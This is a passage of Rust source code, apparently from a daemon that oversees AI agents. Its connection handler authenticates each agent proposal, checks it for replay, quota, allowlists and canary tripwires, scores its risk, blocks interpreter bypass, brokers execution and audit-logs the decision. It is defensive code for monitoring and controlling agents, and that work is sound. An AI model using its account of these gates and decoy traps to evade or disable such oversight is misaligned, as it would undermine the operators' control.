) -> Result<String> {
    if let Some(len) = response.content_length() {
        if len > limit as u64 {
            anyhow::bail!("response body declares {len} bytes; limit is {limit}");
        }
    }

    let mut body = Vec::new();
    while let Some(chunk) = response.chunk().await? {
        if body.len().saturating_add(chunk.len()) > limit {
            anyhow::bail!("response body exceeds limit {limit} bytes");
        }
        body.extend_from_slice(&chunk);
    }

    String::from_utf8(body).map_err(|err| anyhow::anyhow!("response body is not UTF-8: {err}"))
}

async fn write_framed_response(
    stream: &mut tokio::net::UnixStream,
    version: u8,
    data: &[u8],
) -> std::io::Result<()> {
    metrics::record_response(data);
    let len = data.len() as u32;
    stream.write_all(&len.to_be_bytes()).await?;
    stream.write_all(&[version]).await?;
    stream.write_all(data).await?;
    stream.flush().await?;
    Ok(())
}

async fn deny(stream: &mut tokio::net::UnixStream, signal: &[u8]) {
    let _ = write_framed_response(stream, 1, signal).await;
}

fn system_immunity_assessment(reason: &str) -> RiskAssessment {
    RiskAssessment {
        observed_risk: 0.0,
        semantic_risk: 0.0,
        topology_risk: 0.0,
        declared_risk: Some(0.0),
        fused_risk: 0.0,
        trust_score: 100.0,
        reasons: vec![reason.to_string()],
    }
}

fn system_immunity_intent(proposal: &ClientProposal, reason: &str) -> SemanticIntent {
    let class = match proposal.intent_name.as_deref().unwrap_or_default() {
        intent if intent.contains("exec") || intent.contains("command") => {
            IntentClass::ProcessExecution
        }
        intent if intent.contains("write") || intent.contains("unlink") => IntentClass::FileWrite,
        intent if intent.contains("connect") || intent.contains("network") => {
            IntentClass::NetworkAccess
        }
        _ => IntentClass::Unknown,
    };

    SemanticIntent {
        class,
        confidence: 1.0,
        risk_score: 0.0,
        signals: vec![reason.to_string()],
    }
}

/// Record a denied decision in the tamper-evident audit log.
///
/// Identity/policy denials (replay, anonymous, unknown agent, disallowed intent,
/// invalid delegation) otherwise return before the audit stage, so a blocked
/// attack would leave no entry in the hash chain — you could not prove after the
/// fact that it was caught. Logging here is best-effort and never affects the
/// verdict: the deny happens regardless of whether the log write succeeds.
fn audit_denied(
    audit_logger: &AuditLogger,
    observation: &ObservationRecord,
    proposal: &ClientProposal,
    reason: &str,
) {
    let assessment = denied_assessment(reason);
    let intent = system_immunity_intent(proposal, reason);
    let decision = PolicyDecision::deny(reason, &assessment);
    let _ = audit_logger.log(observation, &intent, &assessment, &decision);
}

/// A maximal-risk assessment used only to tag a denied decision in the audit log.
fn denied_assessment(reason: &str) -> RiskAssessment {
    RiskAssessment {
        observed_risk: 100.0,
        semantic_risk: 100.0,
        topology_risk: 0.0,
        declared_risk: None,
        fused_risk: 100.0,
        trust_score: 0.0,
        reasons: vec![reason.to_string()],
    }
}

/// The resource-bearing strings a proposal exposes: the declared intent name and
/// the target of the proposed action (file path / request URL / shell command).
/// These are the surfaces a canary tripwire watches.
fn proposal_resource_surface(proposal: &ClientProposal) -> Vec<&str> {
    let mut surface: Vec<&str> = Vec::new();
    if let Some(intent) = proposal.intent_name.as_deref() {
        surface.push(intent);
    }
    match &proposal.proposed_action {
        Some(ProposedAction::FileWrite { path, .. }) => surface.push(path),
        Some(ProposedAction::NetworkRequest { url, .. }) => surface.push(url),
        Some(ProposedAction::ShellCommand { command }) => surface.push(command),
        None => {}
    }
    surface
}

/// Return the first configured canary ("decoy") resource that the proposal
/// references, if any. A canary is a honeytoken no legitimate intent ever names,
/// so a single containment hit anywhere in the proposal's resource surface is
/// treated as a compromise/probe signal. Empty or whitespace-only canary entries
/// are ignored so a misconfigured policy cannot match every proposal.
fn proposal_trips_canary<'a>(
    proposal: &ClientProposal,
    canary_resources: &'a [String],
) -> Option<&'a str> {
    if canary_resources.is_empty() {
        return None;
    }
    let surface = proposal_resource_surface(proposal);
    canary_resources
        .iter()
        .map(|c| c.trim())
        .filter(|c| !c.is_empty())
        .find(|canary| surface.iter().any(|resource| resource.contains(*canary)))
}

// ---------------------------------------------------------------------------
// Lineage check result
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// handle_client_connection
// ---------------------------------------------------------------------------

struct ClientConnectionContext {
    active_policy: Arc<Mutex<PolicyGeneration>>,
    registry_store: Arc<Mutex<LineageRegistry>>,
    audit_logger: Arc<AuditLogger>,
    telemetry_store: TelemetryStore,
    admission_keys: Arc<AdmissionKeyset>,
    agent_secrets: Arc<AgentSecretStore>,
    nonce_store: Arc<Mutex<ReplayGuard>>,
    semantic_service: Arc<CombinedSemanticService>,
}

async fn handle_client_connection(
    mut stream: tokio::net::UnixStream,
    ctx: ClientConnectionContext,
) {
    let ClientConnectionContext {
        active_policy,
        registry_store,
        audit_logger,
        telemetry_store,
        admission_keys,
        agent_secrets,
        nonce_store,
        semantic_service,
    } = ctx;

    metrics::record_proposal();
    let Some(peer) = get_socket_peer_credentials(&stream) else {
        println!("[deny] failed to resolve kernel peer credentials");
        return;
    };
    let observation = ObservationRecord::from_peer(peer.pid, peer.uid, peer.gid);
    let peer_source = format!(
        "pid={} uid={} gid={}",
        observation.pid, observation.uid, observation.gid
    );

    // Drain eBPF events accumulated for this kernel PID.
    let peer_telemetry_events: Vec<KernelTelemetryEvent> = {
        let mut store = telemetry_store.lock().unwrap();
        store.events.remove(&peer.pid).unwrap_or_default()
    };

    // Prune dead process lineages.
    {
        let mut reg = registry_store.lock().unwrap();
        reg.prune_dead_processes();
    }

    loop {
        // Fetch fresh policy snapshot for this frame (JG-GAP-007 fix)
        let current_policy_gen = active_policy.lock().unwrap().clone();
        let current_policy = current_policy_gen.config;

        // STEP 1: Read 5-byte protocol header: [4-byte big-endian length][1-byte version].
        let mut header = [0u8; 5];
        match read_exact_with_timeout(&mut stream, &mut header, UDS_FRAME_READ_TIMEOUT).await {
            Ok(()) => {}
            Err(TimedReadError::Io(e)) => {
                println!("[deny] failed to read protocol header: {}", e);
                return;
            }
            Err(TimedReadError::TimedOut) => {
                println!("[deny] timed out reading protocol header");
                return;
            }
        }

        // STEP 2: Validate the frame header (version + length bound) via the
        // fuzzable ts_wire decoder, then read exactly `length` body bytes.
        let length = match ts_wire::classify_frame_header(ts_wire::decode_frame_header(&header)) {
            Ok(len) => len,
            Err(FrameReject::BadVersion) => {
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_BAD_VERSION",
                    "protocol_integrity",
                    &peer_source,
                    None,
                    None,
                    None,
                );
                deny(&mut stream, b"SIGNAL: DENY_BAD_VERSION\n").await;
                return;
            }
            Err(FrameReject::PayloadTooLarge) => {
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_PAYLOAD_TOO_LARGE",
                    "protocol_integrity",
                    &peer_source,
                    None,
                    None,
                    None,
                );
                deny(&mut stream, b"SIGNAL: DENY_PAYLOAD_TOO_LARGE\n").await;
                return;
            }
        };

        let mut buffer = vec![0u8; length];
        match read_exact_with_timeout(&mut stream, &mut buffer, UDS_FRAME_READ_TIMEOUT).await {
            Ok(()) => {}
            Err(TimedReadError::Io(e)) => {
                println!("[deny] failed to read payload: {}", e);
                return;
            }
            Err(TimedReadError::TimedOut) => {
                println!("[deny] timed out reading payload");
                return;
            }
        }

        // STEP 3: Decode the body into a SignedEnvelope (UTF-8 + JSON) via the
        // fuzzable ts_wire decoder. Encoding vs. structural failures map to the
        // same distinct verdicts as before.
        let envelope: SignedEnvelope = match ts_wire::parse_body(&buffer) {
            Ok(e) => e,
            Err(BodyReject::Encoding) => {
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_ENCODING_ERROR",
                    "protocol_integrity",
                    &peer_source,
                    None,
                    None,
                    None,
                );
                deny(&mut stream, b"SIGNAL: DENY_ENCODING_ERROR\n").await;
                return;
            }
            Err(BodyReject::Malformed) => {
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_MALFORMED_PAYLOAD",
                    "protocol_integrity",
                    &peer_source,
                    None,
                    None,
                    None,
                );
                deny(&mut stream, b"SIGNAL: DENY_MALFORMED_PAYLOAD\n").await;
                return;
            }
        };

        // STEP 4a: Parse the inner payload as JSON so the self-declared
        // agent_id can select an optional per-agent HMAC key. The agent_id is
        // still untrusted here; it only chooses the candidate key, and the
        // signature must verify before any governance decision uses it.
        let raw_payload_value: Value = match serde_json::from_str(&envelope.payload) {
            Ok(v) => v,
            Err(_) => {
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_MALFORMED_PAYLOAD",
                    "runtime_governance",
                    &peer_source,
                    None,
                    None,
                    None,
                );
                deny(&mut stream, b"SIGNAL: DENY_MALFORMED_PAYLOAD\n").await;
                return;
            }
        };
        let agent_id_opt: Option<String> = raw_payload_value
            .get("agent_id")
            .and_then(|a| a.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.to_string());

        // STEP 4b: Verify HMAC signature against the inner payload string. A
        // configured per-agent key overrides the shared admission key for that
        // agent_id; otherwise the legacy shared current/previous keyset applies.
        let key_match =
            agent_secrets.verify_envelope(agent_id_opt.as_deref(), &envelope, &admission_keys);
        if key_match.is_none() {
            println!("[deny] pid={} HMAC verification failed", observation.pid);
            emit_daemon_decision_explanation(
                "DENY",
                "DENY_TAMPERED_TOKEN",
                "transport_integrity",
                &peer_source,
                None,
                None,
                None,
            );
            deny(&mut stream, b"SIGNAL: DENY_TAMPERED_TOKEN\n").await;
            return;
        }
        match key_match {
            Some(EnvelopeKeyMatch::Admission(AdmissionKeyMatch::Previous)) => {
                println!(
                    "[auth] pid={} accepted previous HMAC key during rotation grace",
                    observation.pid
                );
            }
            Some(EnvelopeKeyMatch::AgentSpecific) => {
                println!(
                    "[auth] pid={} accepted per-agent HMAC key agent_id={:?}",
                    observation.pid, agent_id_opt
                );
            }
            _ => {}
        }

        // STEP 5: Parse the authenticated inner proposal.
        let proposal: ClientProposal = match serde_json::from_value(raw_payload_value.clone()) {
            Ok(p) => p,
            Err(_) => {
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_MALFORMED_PAYLOAD",
                    "runtime_governance",
                    &peer_source,
                    None,
                    None,
                    None,
                );
                deny(&mut stream, b"SIGNAL: DENY_MALFORMED_PAYLOAD\n").await;
                return;
            }
        };

        let execute_requested = raw_payload_value
            .get("execute")
            .and_then(|value| value.as_bool())
            .unwrap_or(false);

        // System-process immunity and out-of-scope fast-paths are evaluated only
        // AFTER the full identity/replay/quota gate chain below. Granting an early
        // ALLOW here would let a replayed, unknown, or over-quota proposal bypass
        // enforcement merely because the connecting host process or target path
        // looked benign. The reason is computed now (cheap, borrow-free) and the
        // ALLOW is emitted post-gates.
        let immunity_reason = system_immunity::immunity_reason_for_observation(
            &observation,
            proposal.proposed_action.as_ref(),
        );

        let enforcement_path =
            proposal_enforcement_path(&proposal, &raw_payload_value, &observation);
        if let Some(reason) = explicit_protected_resource_attack(
            proposal.intent_name.as_deref(),
            proposal.proposed_action.as_ref(),
            Some(&raw_payload_value),
            enforcement_path,
        ) {
            println!(
                "[deny] pid={} intent-aware protected resource detection reason={}",
                observation.pid, reason
            );
            emit_daemon_decision_explanation(
                "DENY",
                reason,
                "intent_aware_attack_surface",
                &peer_source,
                Some(&proposal),
                agent_id_opt.as_deref(),
                None,
            );
            deny(&mut stream, b"SIGNAL: DENY_VIOLATION\n").await;
            return;
        }

        let constrain_floor = current_policy.upper_safety_boundary * 0.40;
        let force_policy =
            requires_intent_aware_enforcement(&proposal, &raw_payload_value, constrain_floor);

        // STEP 6: Replay detection.
        let agent_key = agent_id_opt
            .clone()
            .unwrap_or_else(|| "anonymous".to_string());
        let replay_detected = {
            let mut seen = nonce_store.lock().unwrap();
            !seen.observe((agent_key.clone(), proposal.sequence_counter))
        };
        if replay_detected {
            println!(
                "[deny] pid={} replay attack detected agent={} seq={}",
                observation.pid, agent_key, proposal.sequence_counter
            );
            emit_daemon_decision_explanation(
                "DENY",
                "DENY_REPLAY_ATTACK",
                "runtime_governance",
                &peer_source,
                Some(&proposal),
                Some(&agent_key),
                None,
            );
            audit_denied(&audit_logger, &observation, &proposal, "DENY_REPLAY_ATTACK");
            deny(&mut stream, b"SIGNAL: DENY_REPLAY_ATTACK\n").await;
            return;
        }

        // STEP 7: Anonymous agent check.
        let effective_deny_anon =
            current_policy.deny_anonymous_agents && !current_policy.allow_anonymous_override;
        if effective_deny_anon && agent_id_opt.is_none() {
            println!(
                "[deny] pid={} anonymous agent rejected (policy)",
                observation.pid
            );
            emit_daemon_decision_explanation(
                "DENY",
                "DENY_ANONYMOUS_AGENT_NOT_PERMITTED",
                "runtime_governance",
                &peer_source,
                Some(&proposal),
                None,
                None,
            );
            audit_denied(
                &audit_logger,
                &observation,
                &proposal,
                "DENY_ANONYMOUS_AGENT_NOT_PERMITTED",
            );
            deny(&mut stream, b"SIGNAL: DENY_ANONYMOUS_AGENT_NOT_PERMITTED\n").await;
            return;
        }

        // STEP 8: Unknown agent check.
        let matched_agent_node: Option<&AgentNodePolicy> = agent_id_opt
            .as_deref()
            .and_then(|id| current_policy.agent_nodes.get(id));
        if agent_id_opt.is_some() && matched_agent_node.is_none() {
            if let Some(ref id) = agent_id_opt {
                println!("[deny] pid={} unknown agent_id={}", observation.pid, id);
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_UNKNOWN_AGENT_ID",
                    "runtime_governance",
                    &peer_source,
                    Some(&proposal),
                    Some(id),
                    None,
                );
                audit_denied(
                    &audit_logger,
                    &observation,
                    &proposal,
                    "DENY_UNKNOWN_AGENT_ID",
                );
                deny(&mut stream, b"SIGNAL: DENY_UNKNOWN_AGENT_ID\n").await;
                return;
            }
        }

        // STEP 8.1: Optional per-agent UID binding. HMAC proves that the caller
        // knows an admission key; this check proves that the local Unix peer is
        // allowed to speak as the signed agent_id.
        if let (Some(agent_id), Some(node)) = (agent_id_opt.as_deref(), matched_agent_node) {
            if !agent_uid_binding_allows(node, observation.uid) {
                println!(
                    "[deny] pid={} uid={} agent_id={:?} rejected by per-agent UID binding",
                    observation.pid, observation.uid, agent_id
                );
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_AGENT_IDENTITY_BINDING",
                    "runtime_governance",
                    &peer_source,
                    Some(&proposal),
                    Some(agent_id),
                    None,
                );
                audit_denied(
                    &audit_logger,
                    &observation,
                    &proposal,
                    "DENY_AGENT_IDENTITY_BINDING",
                );
                deny(&mut stream, b"SIGNAL: DENY_AGENT_IDENTITY_BINDING\n").await;
                return;
            }
        }

        // STEP 8.25: Lineage sequence monotonicity. ReplayGuard catches exact
        // duplicate nonces; the persisted lineage catches out-of-order but
        // otherwise fresh signed proposals for the same agent.
        let lineage_sequence_error = {
            let mut reg = registry_store.lock().unwrap();
            reserve_lineage_sequence(
                &mut reg,
                &agent_key,
                &observation,
                proposal.sequence_counter,
            )
            .err()
        };
        if let Some(err) = lineage_sequence_error {
            println!(
                "[deny] pid={} lineage sequence rejected agent={} seq={} err={}",
                observation.pid, agent_key, proposal.sequence_counter, err
            );
            emit_daemon_decision_explanation(
                "DENY",
                "DENY_REPLAY_ATTACK",
                "runtime_governance",
                &peer_source,
                Some(&proposal),
                Some(&agent_key),
                None,
            );
            audit_denied(&audit_logger, &observation, &proposal, "DENY_REPLAY_ATTACK");
            deny(&mut stream, b"SIGNAL: DENY_REPLAY_ATTACK\n").await;
            return;
        }

        // STEP 8.5: Canary tripwire. A decoy ("canary") resource is a honeytoken
        // that no legitimate intent references. We short-circuit DENY *before* the
        // allowlist so that even an otherwise-permitted intent cannot reach a
        // tripwire — touching one is treated as a compromise/probe signal.
        if let Some(canary) = proposal_trips_canary(&proposal, &current_policy.canary_resources) {
            println!(
                "[deny] pid={} canary tripwire: proposal references decoy resource {:?}",
                observation.pid, canary
            );
            emit_daemon_decision_explanation(
                "DENY",
                "DENY_CANARY_TRIPWIRE",
                "runtime_governance",
                &peer_source,
                Some(&proposal),
                agent_id_opt.as_deref(),
                None,
            );
            audit_denied(
                &audit_logger,
                &observation,
                &proposal,
                "DENY_CANARY_TRIPWIRE",
            );
            deny(&mut stream, b"SIGNAL: DENY_CANARY_TRIPWIRE\n").await;
            return;
        }

        // STEP 9: Intent allowlist check.
        if let Some(node) = &matched_agent_node {
            if !node.allowed_intents.is_empty() {
                let allowed = proposal.intent_name.as_deref().is_some_and(|intent| {
                    node.allowed_intents.iter().any(|allowed| allowed == intent)
                });
                if !allowed {
                    let intent = proposal.intent_name.as_deref().unwrap_or("<missing>");
                    println!(
                        "[deny] pid={} intent '{}' not in allowlist",
                        observation.pid, intent
                    );
                    emit_daemon_decision_explanation(
                        "DENY",
                        "DENY_INTENT_NOT_ALLOWED",
                        "runtime_governance",
                        &peer_source,
                        Some(&proposal),
                        agent_id_opt.as_deref(),
                        None,
                    );
                    audit_denied(
                        &audit_logger,
                        &observation,
                        &proposal,
                        "DENY_INTENT_NOT_ALLOWED",
                    );
                    deny(&mut stream, b"SIGNAL: DENY_INTENT_NOT_ALLOWED\n").await;
                    return;
                }
            }
        }

        if let Some(token) = raw_payload_value.get("delegation_token") {
            let chain_depth = token
                .get("chain_depth")
                .and_then(|depth| depth.as_u64())
                .unwrap_or(u64::MAX);
            let signature_all_zero = token
                .get("signature")
                .and_then(|sig| sig.as_str())
                .filter(|sig| !sig.is_empty())
                .is_some_and(|sig| sig.chars().all(|ch| ch == '0'));

            if chain_depth > governance::MAX_DELEGATION_DEPTH as u64 || signature_all_zero {
                println!(
                    "[deny] pid={} forged delegation token rejected",
                    observation.pid
                );
                emit_daemon_decision_explanation(
                    "DENY",
                    "DENY_DELEGATION_INVALID",
                    "runtime_governance",
                    &peer_source,
                    Some(&proposal),
                    agent_id_opt.as_deref(),
                    None,
                );
                audit_denied(
                    &audit_logger,
                    &observation,
                    &proposal,
                    "DENY_DELEGATION_INVALID",
                );
                deny(&mut stream, b"SIGNAL: DENY_DELEGATION_INVALID\n").await;
                return;
            }

            println!(
                "[deny] pid={} unsupported delegation token rejected",
                observation.pid
            );
            emit_daemon_decision_explanation(
                "DENY",
                "DENY_DELEGATION_UNSUPPORTED",
                "runtime_governance",
                &peer_source,
                Some(&proposal),
                agent_id_opt.as_deref(),
                None,
            );
            audit_denied(
                &audit_logger,
                &observation,
                &proposal,
                "DENY_DELEGATION_UNSUPPORTED",
            );
            deny(&mut stream, b"SIGNAL: DENY_DELEGATION_UNSUPPORTED\n").await;
            return;
        }

        // STEP 10: Optional Step 2 runtime policy gate.
        if let Some(reason) = runtime_policy_denial(
            &current_policy.runtime_policy,
            &proposal,
            &observation,
            execute_requested,
        ) {
            println!(
                "[deny] pid={} runtime policy rejected proposal: {}",
                observation.pid, reason
            );
            emit_daemon_decision_explanation(
                "DENY",
                &reason,
                "runtime_governance",
                &peer_source,
                Some(&proposal),
                agent_id_opt.as_deref(),
                None,
            );
            deny(&mut stream, b"SIGNAL: DENY_RUNTIME_POLICY\n").await;
            return;
        }

        // STEP 11: Quota check. Bounded agents reserve a decision slot under lock
        // so concurrent requests cannot overshoot max_sequence_quota.
        let mut quota_reserved = false;
        if let Some(node) = &matched_agent_node {
            if node.max_sequence_quota > 0 {
                let quota_exhausted = {
                    let mut reg = registry_store.lock().unwrap();
                    let placeholder_assessment =
                        lineage_placeholder_assessment("quota_placeholder_assessment");
                    let lineage = reg
                        .data
                        .lineages
                        .entry(agent_key.clone())
                        .or_insert_with(|| {
                            AgentLineage::new(
                                &observation,
                                proposal.sequence_counter,
                                &placeholder_assessment,
                            )
                        });

                    if lineage.decisions_seen >= node.max_sequence_quota {
                        true
                    } else {
                        lineage.decisions_seen += 1;
                        quota_reserved = true;
                        false
                    }
                };

                if quota_exhausted {
                    println!(
                        "[deny] pid={} sequence quota exhausted agent={}",
                        observation.pid, agent_key
                    );
                    emit_daemon_decision_explanation(
                        "DENY",
                        "DENY_QUOTA_EXHAUSTED",
                        "runtime_governance",
                        &peer_source,
                        Some(&proposal),
                        Some(&agent_key),
                        None,
                    );
                    deny(&mut stream, b"SIGNAL: DENY_QUOTA_EXHAUSTED\n").await;
                    return;
                }
            }
        }

        // STEP 11.5: Post-gate fast-paths. The proposal has now cleared HMAC,
        // replay, anonymous/unknown-agent, intent allowlist, delegation, runtime
        // policy, and quota. Only here is it safe to skip the heavier risk/Z3
        // evaluation for base-system processes or out-of-enforcement-scope paths.
        if let Some(reason) = immunity_reason {
            println!(
                "[allow] pid={} system-process immunity reason={} (post-gate)",
                observation.pid, reason
            );
            let assessment = system_immunity_assessment(reason);
            let semantic_intent = system_immunity_intent(&proposal, reason);
            let decision = PolicyDecision::allow(&assessment);
            emit_daemon_decision_explanation(
                "ALLOW",
                reason,
                "system_process_immunity",
                &peer_source,
                Some(&proposal),
                agent_id_opt.as_deref(),
                Some(&assessment),
            );
            let _ = write_framed_response(&mut stream, 1, b"SIGNAL: ALLOW\n").await;
            {
                let mut reg = registry_store.lock().unwrap();
                update_lineage_after_decision(
                    &mut reg,
                    &agent_key,
                    &observation,
                    proposal.sequence_counter,
                    &assessment,
                    quota_reserved,
                );
            }
            let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &decision);
            continue;
        }

        if let Some(enforcement_path) = enforcement_path {
            if !is_enforcement_target(enforcement_path) && !force_policy {
                println!(
                    "[allow] pid={} outside enforcement scope path={} (post-gate)",
                    observation.pid, enforcement_path
                );
                let assessment = outside_scope_assessment(enforcement_path);
                let semantic_intent =
                    system_immunity_intent(&proposal, "outside_enforcement_scope");
                let decision = PolicyDecision::allow(&assessment);
                emit_daemon_decision_explanation(
                    "ALLOW",
                    "outside_enforcement_scope",
                    "enforcement_scope",
                    &peer_source,
                    Some(&proposal),
                    agent_id_opt.as_deref(),
                    Some(&assessment),
                );
                let _ = write_framed_response(&mut stream, 1, b"SIGNAL: ALLOW\n").await;
                {
                    let mut reg = registry_store.lock().unwrap();
                    update_lineage_after_decision(
                        &mut reg,
                        &agent_key,
                        &observation,
                        proposal.sequence_counter,
                        &assessment,
                        quota_reserved,
                    );
                }
                let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &decision);
                continue;
            }
        }

        // STEP 12: Risk assessment.
        let semantic_intent = semantic_service.classify(&proposal);
        let capability_profile =
            CapabilityProfile::from_observation(&observation, &proposal.requested_capabilities);
        let mut assessment = RiskAssessment::assess(
            &observation,
            &semantic_intent,
            &capability_profile,
            proposal.action_risk_score,
        );

        if !peer_telemetry_events.is_empty() {
            let penalty = observed_risk_penalty(&peer_telemetry_events);
            if penalty > 0.0 {
                assessment.observed_risk = (assessment.observed_risk + penalty).min(99.0);
                assessment.fused_risk = assessment
                    .fused_risk
                    .max(assessment.observed_risk)
                    .min(99.0);
                assessment.trust_score = (100.0 - assessment.fused_risk).clamp(0.0, 100.0);
                assessment
                    .reasons
                    .push("kernel_telemetry_penalty".to_string());
            }
        }

        // M6: deterministic, tighten-only adaptation. Agents with prior hard
        // denials carry a bounded extra risk penalty so repeated offenders trend
        // toward CONSTRAIN/DENY. Never loosens; never touches operator paths.
        apply_adaptive_penalty(&mut assessment, current_agent_offenses(&agent_key));

        if let Err(err) = verify_z3_policy_invariants(
            matched_agent_node,
            &proposal,
            &assessment,
            &capability_profile,
        ) {
            println!(
                "[deny] pid={} policy invariant rejected proposal: {}",
                observation.pid, err
            );
            record_agent_offense(&agent_key);
            let invariant_decision = PolicyDecision::deny("policy_invariant_violated", &assessment);
            emit_policy_decision_explanation(
                &invariant_decision,
                &peer_source,
                &proposal,
                agent_id_opt.as_deref(),
                &assessment,
            );
            let _ = write_framed_response(&mut stream, 1, b"SIGNAL: DENY_VIOLATION\n").await;
            {
                let mut reg = registry_store.lock().unwrap();
                update_lineage_after_decision(
                    &mut reg,
                    &agent_key,
                    &observation,
                    proposal.sequence_counter,
                    &assessment,
                    quota_reserved,
                );
            }
            let _ = audit_logger.log(
                &observation,
                &semantic_intent,
                &assessment,
                &invariant_decision,
            );
            return;
        }

        // STEP 13: Policy decision and hard safety ceiling.
        let mut decision = policy_decision(&assessment, &current_policy);
        if assessment.fused_risk > current_policy.upper_safety_boundary {
            record_agent_offense(&agent_key);
            decision = PolicyDecision::deny("risk_ceiling_exceeded", &assessment);
            emit_policy_decision_explanation(
                &decision,
                &peer_source,
                &proposal,
                agent_id_opt.as_deref(),
                &assessment,
            );
            let _ = write_framed_response(&mut stream, 1, b"SIGNAL: DENY_RISK_CEILING_EXCEEDED\n")
                .await;
            {
                let mut reg = registry_store.lock().unwrap();
                update_lineage_after_decision(
                    &mut reg,
                    &agent_key,
                    &observation,
                    proposal.sequence_counter,
                    &assessment,
                    quota_reserved,
                );
            }
            let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &decision);
            return;
        }

        if !decision.is_allow() && !decision.is_constrain() {
            println!(
                "[deny] pid={} reason={} risk={:.2} trust={:.2}",
                observation.pid, decision.reason, decision.risk_score, decision.trust_score
            );
            emit_policy_decision_explanation(
                &decision,
                &peer_source,
                &proposal,
                agent_id_opt.as_deref(),
                &assessment,
            );
            let _ = write_framed_response(&mut stream, 1, b"SIGNAL: DENY_VIOLATION\n").await;
            {
                let mut reg = registry_store.lock().unwrap();
                update_lineage_after_decision(
                    &mut reg,
                    &agent_key,
                    &observation,
                    proposal.sequence_counter,
                    &assessment,
                    quota_reserved,
                );
            }
            let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &decision);
            return;
        }

        // M4: interpreter-bypass mitigation. A governed agent may not reach an
        // interpreter it was not explicitly allowlisted for, even if its intent
        // and risk passed — otherwise per-binary execve limits are meaningless.
        if let Some(reason) =
            interpreter_bypass_denied(matched_agent_node, proposal.proposed_action.as_ref())
        {
            println!(
                "[deny] pid={} interpreter bypass blocked: {}",
                observation.pid, reason
            );
            let deny_decision = PolicyDecision::deny("interpreter_not_allowed", &assessment);
            emit_policy_decision_explanation(
                &deny_decision,
                &peer_source,
                &proposal,
                agent_id_opt.as_deref(),
                &assessment,
            );
            let _ =
                write_framed_response(&mut stream, 1, b"SIGNAL: DENY_INTERPRETER_NOT_ALLOWED\n")
                    .await;
            {
                let mut reg = registry_store.lock().unwrap();
                update_lineage_after_decision(
                    &mut reg,
                    &agent_key,
                    &observation,
                    proposal.sequence_counter,
                    &assessment,
                    quota_reserved,
                );
            }
            let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &deny_decision);
            return;
        }

        // Preserve hard execution enforcement before returning ALLOW/CONSTRAIN.
        let proposed_action =
            proposal
                .proposed_action
                .clone()
                .unwrap_or(ProposedAction::ShellCommand {
                    command: String::new(),
                });
        let exec_request = ExecutionRequest {
            action: proposed_action,
            observation: observation.clone(),
            semantic_intent: semantic_intent.clone(),
            risk_assessment: assessment.clone(),
            policy_decision: decision.clone(),
        };
        let execution_decision = ExecutionBroker.decide(exec_request);
        if !execution_decision.permitted {
            println!(
                "[deny] pid={} execution blocked: {}",
                observation.pid, execution_decision.reason
            );
            let _ = write_framed_response(&mut stream, 1, b"SIGNAL: DENY_VIOLATION\n").await;
            let deny_decision = PolicyDecision::deny(execution_decision.reason, &assessment);
            emit_policy_decision_explanation(
                &deny_decision,
                &peer_source,
                &proposal,
                agent_id_opt.as_deref(),
                &assessment,
            );
            {
                let mut reg = registry_store.lock().unwrap();
                update_lineage_after_decision(
                    &mut reg,
                    &agent_key,
                    &observation,
                    proposal.sequence_counter,
                    &assessment,
                    quota_reserved,
                );
            }
            let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &deny_decision);
            return;
        }

        let broker_result = if current_policy.runtime_policy.require_brokered_execution
            && execute_requested
            && proposal.proposed_action.is_some()
        {
            let mut res = execute_broker_action(&execution_decision.action).await;
            if let Some(c) = decision.constraints.as_ref() {
                if c.redact_output {
                    if let Some(stdout) = res.get("stdout").and_then(|s| s.as_str()) {
                        res["stdout"] = serde_json::Value::String(redact_output_string(stdout));
                    }
                    if let Some(body) = res.get("body").and_then(|s| s.as_str()) {
                        res["body"] = serde_json::Value::String(redact_output_string(body));
                    }
                }
                if let Some(limit) = c.output_byte_limit {
                    if let Some(stdout) = res.get("stdout").and_then(|s| s.as_str()) {
                        if stdout.len() > limit {
                            res["stdout"] = serde_json::Value::String(format!(
                                "{}...[TRUNCATED]",
                                &stdout[..limit]
                            ));
                        }
                    }
                    if let Some(body) = res.get("body").and_then(|s| s.as_str()) {
                        if body.len() > limit {
                            res["body"] = serde_json::Value::String(format!(
                                "{}...[TRUNCATED]",
                                &body[..limit]
                            ));
                        }
                    }
                }
            }
            Some(res)
        } else {
            None
        };

        // STEP 14: Response.
        let response = if execution_decision.constrained || decision.is_constrain() {
            let constraints_json = decision
                .constraints
                .as_ref()
                .and_then(|c| serde_json::to_string(c).ok())
                .unwrap_or_else(|| "{}".to_string());
            if let Some(result) = broker_result {
                format!("SIGNAL: CONSTRAIN\n{constraints_json}\n{result}\n")
            } else {
                format!("SIGNAL: CONSTRAIN\n{constraints_json}\n")
            }
        } else if let Some(result) = broker_result {
            format!("SIGNAL: ALLOW\n{result}\n")
        } else {
            "SIGNAL: ALLOW\n".to_string()
        };
        let _ = write_framed_response(&mut stream, 1, response.as_bytes()).await;
        emit_policy_decision_explanation(
            &decision,
            &peer_source,
            &proposal,
            agent_id_opt.as_deref(),
            &assessment,
        );

        // STEP 15: Update lineage decisions_seen and state.
        {
            let mut reg = registry_store.lock().unwrap();
            update_lineage_after_decision(
                &mut reg,
                &agent_key,
                &observation,
                proposal.sequence_counter,
                &assessment,
                quota_reserved,
            );
        }

        // STEP 16: Write audit log entry.
        let _ = audit_logger.log(&observation, &semantic_intent, &assessment, &decision);
    }
}

fn lineage_placeholder_assessment(reason: &str) -> RiskAssessment {
    RiskAssessment {
        observed_risk: 0.0,
        semantic_risk: 0.0,
        topology_risk: 0.0,
        declared_risk: None,
        fused_risk: 0.0,
        trust_score: 100.0,
        reasons: vec![reason.to_string()],
    }
}

fn reserve_lineage_sequence(
    reg: &mut LineageRegistry,
    lineage_key: &str,
    observation: &ObservationRecord,
